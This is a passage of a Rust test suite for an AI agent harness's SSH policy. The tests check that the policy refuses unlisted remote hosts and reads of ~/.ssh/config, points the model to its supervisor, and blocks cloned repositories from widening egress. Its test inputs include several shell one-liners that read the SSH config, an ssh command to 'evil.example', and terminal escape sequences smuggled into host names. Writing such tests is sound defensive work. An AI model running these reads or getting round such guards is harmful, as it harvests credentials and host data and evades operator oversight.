            "python3 -c 'print(open(\"~/.ssh/config\").read())'",
            "bash -c 'cat ~/.ssh/config'",
            "echo $(cat ~/.ssh/config)",
            "echo `cat ~/.ssh/config`",
        ] {
            let refusal = match policy().check_command(command) {
                Ok(()) => panic!("expected SSH-config refusal for {command:?}"),
                Err(refusal) => refusal,
            };
            assert!(
                refusal.reason().contains("ask the supervisor"),
                "config refusal must tell the model to ask the supervisor: {command:?} -> {}",
                refusal.reason()
            );
        }
    }

    #[test]
    fn known_hosts_is_not_refused() {
        // Deliberate scope: known_hosts carries keys/hostnames but no `Host` aliases, so it is
        // not a hostname-harvesting source and this guard leaves it alone.
        assert_allowed("cat ~/.ssh/known_hosts");
        assert!(policy().check_read_path("~/.ssh/known_hosts").is_ok());
    }

    #[test]
    fn innocuous_commands_containing_ssh_are_not_refused() {
        for command in [
            "grep -rn ssh src",
            "git log -- scripts/release.sh",
            "echo ssh build.example",
            "rg ssh crates/",
            "cat docs/ssh-notes.md",
            "ssh-keygen -lf ~/.ssh/id_ed25519.pub",
            "python3 -c 'print(\"ssh\")'",
            "git log -- '~/.ssh/config'",
        ] {
            assert_allowed(command);
        }
    }

    #[test]
    fn read_paths_are_judged_for_ssh_config() {
        let policy = policy();
        for path in [
            "~/.ssh/config",
            "$HOME/.ssh/config",
            "${HOME}/.ssh/config",
            "/opt/fixture/.ssh/config",
            ".ssh/config",
            "~/.ssh/ssh_config",
            "~/.ssh/config.d/99-extra",
            "~/.ssh/*config*",
        ] {
            let refusal = match policy.check_read_path(path) {
                Ok(()) => panic!("expected refusal for Read path {path:?}"),
                Err(refusal) => refusal,
            };
            assert!(
                refusal.reason().contains("ask the supervisor"),
                "Read refusal must tell the model to ask the supervisor: {path:?} -> {}",
                refusal.reason()
            );
        }
        for path in [
            "~/.ssh/known_hosts",
            "/opt/fixture/project/config.toml",
            "docs/spec/configuration.md",
        ] {
            assert!(
                policy.check_read_path(path).is_ok(),
                "must not refuse Read of {path:?}"
            );
        }
        // The `Grep` tool's search root is judged by the same rule.
        for path in ["~/.ssh/config", "~/.ssh", "~/.ssh/config.d"] {
            let input = serde_json::json!({ "pattern": "Host", "path": path });
            let refusal = policy
                .check_request("Grep", &input)
                .expect_err("Grep must not be allowed to read SSH config");
            assert!(
                refusal.reason().contains("ask the supervisor"),
                "Grep refusal must tell the model to ask the supervisor: {refusal}"
            );
        }
        assert!(
            policy
                .check_request(
                    "Grep",
                    &serde_json::json!({ "pattern": "ssh", "path": "crates/" })
                )
                .is_ok(),
            "a Grep of the workspace is not an SSH-config read"
        );
    }

    #[test]
    fn the_shipped_default_holds_loopback_and_nothing_else() {
        // The product ships no deployment's machine names, so a bare policy reaches only the
        // local machine. This is the discriminator that keeps a host from creeping back into
        // DEFAULT_ALLOW_HOSTS unnoticed: re-add one and this test fails until it is reworded.
        assert!(DEFAULT_ALLOW_HOSTS.is_empty(), "{DEFAULT_ALLOW_HOSTS:?}");
        for host in LOOPBACK_HOSTS {
            assert!(policy().allows(host), "{host} is loopback");
        }
        assert!(policy().check_command("ssh localhost true").is_ok());
        let refusal = policy()
            .check_command("ssh anywhere.example true")
            .expect_err("a bare policy refuses every remote host");
        assert!(
            refusal.reason().contains("JACK_SSH_ALLOW_HOSTS"),
            "the refusal must name the variable that widens the list: {}",
            refusal.reason()
        );
    }

    #[test]
    fn the_environment_override_extends_the_defaults() {
        let extended = SshPolicy::from_values(Some("new-runner, other.example"));
        assert!(extended.allows("new-runner"));
        assert!(extended.allows("other.example"));
        assert!(
            extended.allows("localhost"),
            "an override must EXTEND, not replace, the built-in defaults"
        );
        assert!(!extended.allows("not-added.example"));
        assert_eq!(
            extended.check_command("ssh new-runner true"),
            Ok(()),
            "a host added through the override is allowed"
        );
        let refusal = extended
            .check_command("ssh not-added.example true")
            .expect_err("an unlisted host is still refused");
        assert!(
            refusal.reason().contains("JACK_SSH_ALLOW_HOSTS"),
            "the refusal names the allowlist sources consulted: {}",
            refusal.reason()
        );
    }

    #[test]
    fn the_default_policy_refuses_a_host_the_override_adds() {
        // Discriminator: the same command is refused by the defaults and allowed by the
        // extended policy, so the override is what changed the verdict.
        let extended = policy().with_extra_hosts(["new-runner"]);
        assert!(policy().check_command("ssh new-runner true").is_err());
        assert!(extended.check_command("ssh new-runner true").is_ok());
    }

    #[test]
    fn the_refusal_names_the_offending_host_and_the_sources() {
        let refusal = policy()
            .check_command("ssh user@evil.example true")
            .expect_err("refused");
        let reason = refusal.reason();
        assert!(reason.contains("`evil.example`"), "{reason}");
        assert!(reason.contains("built-in defaults"), "{reason}");
        assert!(reason.contains("ask the supervisor"), "{reason}");
    }

    /// A unique scratch config home under the OS temp dir.
    fn scratch(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("jack-782-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("scratch dir");
        dir
    }

    /// Serialises the two `from_process` cases: both point `JACK_CONFIG_DIR` at their own scratch
    /// home, and the variable is process-global.
    static ENV_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

    /// Write `env.JACK_SSH_ALLOW_HOSTS` into the user settings layer of `dir`.
    fn write_user_env(dir: &Path, hosts: &str) -> jack_config::SettingsLayers {
        std::fs::write(
            dir.join("settings.json"),
            format!(r#"{{"env":{{"JACK_SSH_ALLOW_HOSTS":"{hosts}"}}}}"#),
        )
        .expect("write settings");
        jack_config::SettingsLayers::resolve(&std::env::current_dir().expect("cwd"), dir)
    }

    /// #782 parts 1 and 2, through the production entry point: `from_process` reads the operator's
    /// own settings `env` on EVERY call, and unions it with the inherited variable.
    ///
    /// Both halves fail on the pre-#782 code: the settings value was never read at all, so the
    /// `first.example` host was refused, and with the variable also exported the settings host
    /// stayed refused because the inherited value alone was used.
    #[test]
    fn from_process_reads_settings_live_and_unions_it_with_the_inherited_env() {
        let _guard = ENV_LOCK
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let home = scratch("union");
        write_user_env(&home, "settings-only.example");
        std::env::set_var("JACK_CONFIG_DIR", &home);
        std::env::set_var(SSH_ALLOW_HOSTS_ENV, "env-only.example");

        let policy = SshPolicy::from_process();
        assert!(
            policy.allows("settings-only.example"),
            "the settings host must be applied to the next command: {policy:?}"
        );
        assert!(
            policy.allows("env-only.example"),
            "the inherited host is still allowed — the union only ever widens"
        );
        assert!(policy.allows("localhost"), "loopback is never lost");
        assert!(
            policy.check_command("ssh absent.example true").is_err(),
            "a host in NEITHER source is still refused"
        );
        // Both contributing sources are named, so the model can tell which lists applied.
        let sources = policy.sources_description();
        for needle in ["settings.json", SSH_ALLOW_HOSTS_ENV] {
            assert!(
                sources.contains(needle),
                "`{needle}` missing from {sources}"
            );
        }

        // A live edit — no restart, no new policy object, just the next call.
        write_user_env(&home, "settings-only.example,added-later.example");
        let after = SshPolicy::from_process();
        assert!(
            after.allows("added-later.example"),
            "an edit to the settings file must apply to the next resolution: {after:?}"
        );
        assert!(
            after.allows("settings-only.example"),
            "the earlier host stays"
        );

        std::env::remove_var(SSH_ALLOW_HOSTS_ENV);
        std::env::remove_var("JACK_CONFIG_DIR");
        let _ = std::fs::remove_dir_all(&home);
    }

    /// A cloned repo must not be able to widen egress: only the operator's own settings file may
    /// add hosts. `crates/jack-perm`'s project and local layers live at `<cwd>/.jack/`, and `.jack/`
    /// is not gitignored beyond `debug/` (`.gitignore`), so a repo can ship its own list. Here the
    /// operator's home carries `user.example` and the repo's two layers carry hosts of their own.
    #[test]
    fn a_cloned_repo_cannot_widen_the_allowlist() {
        // #874: this test builds a policy, which reads the process-global variable and can fire a
        // once-per-process notice. Without the lock it is the one lasting racer against the three
        // notice cases below: it can `swap(true)` the latch between a guarded case's `store(false)`
        // and its assertion, so that case's notice never fires and it fails on `got []` — a red that
        // names the wrong file and a PR that does not touch this module.
        let _guard = ENV_LOCK
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let layers = scratch_layers("cloned-repo");
        write_layer_env(&layers.user, "user.example");
        write_layer_env(&layers.project, "project.example");
        write_layer_env(&layers.local, "local.example");

        let policy = SshPolicy::from_settings_layers(&layers);
        assert!(
            policy.allows("user.example"),
            "the operator's own settings file still widens: {policy:?}"
        );
        assert!(
            !policy.allows("project.example"),
            "a committed `.jack/settings.json` must not widen egress: {policy:?}"
        );
        assert!(
            !policy.allows("local.example"),
            "`settings.local.json` in a clone must not widen egress: {policy:?}"
        );

        // The refusal names the one file that actually applied, not every file consulted.
        let sources = policy.sources_description();
        assert!(sources.contains("settings.json"), "{sources}");
        assert_eq!(
            sources.matches(".jack").count(),
            0,
            "no repo layer is named as a widening source: {sources}"
        );
    }

    /// The operator's file is named first and the inherited variable after it, so the refusal reads
    /// in the order the policy was built.
    #[test]
    fn the_operator_file_is_named_before_the_inherited_variable() {
        let _guard = ENV_LOCK
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let layers = scratch_layers("order");
        write_layer_env(&layers.user, "user.example");
        write_layer_env(&layers.project, "project.example");
        std::env::set_var(SSH_ALLOW_HOSTS_ENV, "env.example");

        let policy = SshPolicy::from_settings_layers(&layers);
        std::env::remove_var(SSH_ALLOW_HOSTS_ENV);
        let sources = policy.sources_description();
        let file = sources.find("settings.json").expect("user file named");
        let inherited = sources
            .find(SSH_ALLOW_HOSTS_ENV)
            .unwrap_or_else(|| panic!("inherited value not named: {sources}"));
        assert!(
            file < inherited,
            "the settings source must be named before the inherited one: {sources}"
        );
        assert!(
            policy.allows("env.example"),
            "the inherited host still applies: {policy:?}"
        );
    }

    /// A scratch [`jack_config::SettingsLayers`] with all four paths under one temp root, and the
    /// parent directories created. Distinct from [`scratch`] because these cases must not depend on
    /// the process cwd or on `JACK_CONFIG_DIR`.
    fn scratch_layers(tag: &str) -> jack_config::SettingsLayers {
        let root = scratch(tag);
        let user = root.join("user");
        let project = root.join("project");
        std::fs::create_dir_all(&user).expect("user dir");
        std::fs::create_dir_all(&project).expect("project dir");
        jack_config::SettingsLayers {
            managed: root.join("managed-settings.json"),
            user: user.join("settings.json"),
            project: project.join(".jack/settings.json"),
            local: project.join(".jack/settings.local.json"),
        }
    }

    /// Write `env.{SSH_ALLOW_HOSTS_ENV}` into an arbitrary layer path.
    fn write_layer_env(path: &Path, hosts: &str) {
        std::fs::create_dir_all(path.parent().expect("layer parent")).expect("layer dir");
        std::fs::write(
            path,
            format!(r#"{{"env":{{"{SSH_ALLOW_HOSTS_ENV}":"{hosts}"}}}}"#),
        )
        .expect("write layer");
    }

    /// Install a process-wide diagnostic sink and return the lines it captured.
    ///
    /// `diag::install` is first-wins, so the sink is installed once and every caller shares the
    /// same buffer ([`DIAG_LINES`]) — a second `capture_diag` that installed a fresh `Arc` would
    /// hand back a buffer nothing writes to. Callers clear it under [`ENV_LOCK`] before asserting.
    fn capture_diag() -> std::sync::Arc<std::sync::Mutex<Vec<String>>> {
        let seen = DIAG_LINES.get_or_init(|| {
            let seen: std::sync::Arc<std::sync::Mutex<Vec<String>>> =
                std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
            let sink_seen = std::sync::Arc::clone(&seen);
            let sink: jack_provider::diag::Sink = std::sync::Arc::new(move |line: &str| {
                sink_seen.lock().unwrap().push(line.to_string());
                true
            });
            jack_provider::diag::install(sink);
            seen
        });
        std::sync::Arc::clone(seen)
    }

    /// The single shared capture buffer behind [`capture_diag`].
    static DIAG_LINES: std::sync::OnceLock<std::sync::Arc<std::sync::Mutex<Vec<String>>>> =
        std::sync::OnceLock::new();

    /// #782: when the operator's settings file and the inherited variable name different lists,
    /// the union still applies (nothing regresses) AND the operator is told **once**, by name,
    /// that the launcher's variable is also in play. The silent half of the extend is the gap:
    /// the union alone leaves the operator believing only the file they edited applies.
    ///
    /// The notice goes out through [`jack_provider::diag`] - the `-!-` notice row, or stderr when
    /// no renderer owns the terminal. That is a surface a peer session, a memory entry or tool
    /// output cannot author, unlike an `SshRefusal`, which only exists when something is refused.
    #[test]
    fn a_disagreement_between_settings_and_the_inherited_env_is_noticed_once() {
        let _guard = ENV_LOCK
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        // A prior case may already have burned the once-per-process latch; this case owns the flag
        // for as long as it holds the lock.
        DISAGREEMENT_NOTICED.store(false, std::sync::atomic::Ordering::Relaxed);

        let seen = capture_diag();
        seen.lock().unwrap().clear();
        let home = scratch("disagree");
        write_user_env(&home, "alpha.example,shared.example");
        std::env::set_var("JACK_CONFIG_DIR", &home);
        std::env::set_var(SSH_ALLOW_HOSTS_ENV, "shared.example,gamma.example");

        let first = SshPolicy::from_process();
        // (a) the union is still the union - the notice must not change what is allowed.
        for host in ["alpha.example", "shared.example", "gamma.example"] {
            assert!(
                first.allows(host),
                "`{host}` must still be allowed: {first:?}"
            );
        }

        // (b) exactly one line, naming BOTH lists so the operator learns which two disagree.
        let lines = seen.lock().unwrap().clone();
        assert_eq!(lines.len(), 1, "expected exactly one notice, got {lines:?}");
        let notice = &lines[0];
        for needle in [
            "alpha.example",
            "gamma.example",
            SSH_ALLOW_HOSTS_ENV,
            "settings.json",
        ] {
            assert!(notice.contains(needle), "`{needle}` missing from {notice}");
        }

        // Once per process: the very next resolution is silent.
        let second = SshPolicy::from_process();
        assert!(second.allows("alpha.example"), "the union still holds");
        assert_eq!(
            seen.lock().unwrap().len(),
            1,
            "a second build must not repeat the notice"
        );

        std::env::remove_var(SSH_ALLOW_HOSTS_ENV);
        std::env::remove_var("JACK_CONFIG_DIR");
        let _ = std::fs::remove_dir_all(&home);
    }

    /// #782 F1: a settings file that does not parse contributes nothing — the fail-closed
    /// direction — but the operator is TOLD, once, naming the file and the reason.
    ///
    /// Silence here is the worst case for the operator: they just hand-edited the file, their
    /// hosts vanish, and the refusal they hit names only the defaults and the variable with no
    /// hint that their own file failed. `NotFound` stays silent, so this must not over-fire on an
    /// absent file either.
    #[test]
    fn an_unreadable_settings_file_is_noticed_once_and_still_fails_closed() {
        let _guard = ENV_LOCK
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        SETTINGS_UNREADABLE_NOTICED.store(false, std::sync::atomic::Ordering::Relaxed);
        DISAGREEMENT_NOTICED.store(false, std::sync::atomic::Ordering::Relaxed);

        let seen = capture_diag();
        seen.lock().unwrap().clear();
        let home = scratch("unreadable");
        // Truncated mid-write: exactly what an interrupted editor save leaves behind.
        std::fs::write(
            home.join("settings.json"),
            r#"{"env":{"JACK_SSH_ALLOW_HOSTS":"#,
        )
        .expect("write broken settings");
        std::env::set_var("JACK_CONFIG_DIR", &home);
        std::env::set_var(SSH_ALLOW_HOSTS_ENV, "still-allowed.example");

        let policy = SshPolicy::from_process();

        // (a) fail-closed: the file's hosts are gone, the variable still applies.
        assert!(
            policy.allows("still-allowed.example"),
            "the variable must still apply: {policy:?}"
        );

        // (b) one line naming the path and the reason.
        let lines = seen.lock().unwrap().clone();
        assert_eq!(lines.len(), 1, "expected exactly one notice, got {lines:?}");
        let notice = &lines[0];
        for needle in [
            "settings.json",
            "unreadable",
            "ignored",
            SSH_ALLOW_HOSTS_ENV,
        ] {
            assert!(notice.contains(needle), "`{needle}` missing from {notice}");
        }
        assert!(
            !notice.chars().any(char::is_control),
            "the notice must carry no control characters: {notice:?}"
        );

        // (c) once per process.
        let _second = SshPolicy::from_process();
        assert_eq!(
            seen.lock().unwrap().len(),
            1,
            "a second build must not repeat the notice"
        );

        std::env::remove_var(SSH_ALLOW_HOSTS_ENV);
        std::env::remove_var("JACK_CONFIG_DIR");
        let _ = std::fs::remove_dir_all(&home);
    }

    /// #782 F2: hosts reach a `Span::styled` unfiltered, so a stray `\r` or ESC executes at draw
    /// (OSC 52 rewrites the clipboard). The line must carry no control character, and a long list
    /// must be bounded rather than painted as one enormous row.
    #[test]
    fn the_notice_folds_control_characters_and_is_bounded() {
        let _guard = ENV_LOCK
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        DISAGREEMENT_NOTICED.store(false, std::sync::atomic::Ordering::Relaxed);

        let seen = capture_diag();
        seen.lock().unwrap().clear();
        let home = scratch("controlch");

        // A bare `\r` and a real CSI sequence mid-host, plus enough hosts to overflow the bound.
        // Both are written escaped: serde_json rejects a raw control character inside a string,
        // so an unescaped `\r` here would fail the parse and exercise F1 instead.
        let many: Vec<String> = (0..80).map(|n| format!("h{n:02}.example")).collect();
        let mut hosts = many.join(",");
        hosts.push_str(",carriage\\rreturn.example,esc\\u001b[31mcolour.example");
        std::fs::write(
            home.join("settings.json"),
            format!(r#"{{"env":{{"JACK_SSH_ALLOW_HOSTS":"{hosts}"}}}}"#),
        )
        .expect("write settings");
        std::env::set_var("JACK_CONFIG_DIR", &home);
        std::env::set_var(SSH_ALLOW_HOSTS_ENV, "other.example");

        let policy = SshPolicy::from_process();
        assert!(policy.allows("other.example"));

        let lines = seen.lock().unwrap().clone();
        assert_eq!(lines.len(), 1, "expected exactly one notice, got {lines:?}");
        let notice = &lines[0];

        assert!(
            !notice.chars().any(char::is_control),
            "no control character may reach the span: {notice:?}"
        );
        assert!(
            notice.chars().count() <= MAX_NOTICE_LEN + 1,
            "the line must stay bounded, got {} chars",
            notice.chars().count()
        );
        assert!(
            notice.ends_with('…'),
            "a clipped line must mark itself: {notice:?}"
        );
        // The folded pieces are still readable, split by a space rather than glued together.
        assert!(notice.contains("carriage return.example"), "{notice}");
        assert!(notice.contains("esc [31mcolour.example"), "{notice}");

        std::env::remove_var(SSH_ALLOW_HOSTS_ENV);
        std::env::remove_var("JACK_CONFIG_DIR");
        let _ = std::fs::remove_dir_all(&home);
    }

    /// A source that adds nothing is not named, so the refusal does not imply an empty list was
    /// consulted and the sources stay honest.
    #[test]
    fn a_source_that_contributes_nothing_is_not_named() {
        let policy = SshPolicy::from_parts(&[], None);
        assert_eq!(policy.sources_description(), "built-in defaults");

        let partial = SshPolicy::from_parts(
            &[("empty-settings".to_string(), String::new())],
            Some("h.example"),
        );
        assert!(partial.allows("h.example"));
        assert!(
            !partial.sources_description().contains("empty-settings"),
            "{}",
            partial.sources_description()
        );
    }
}
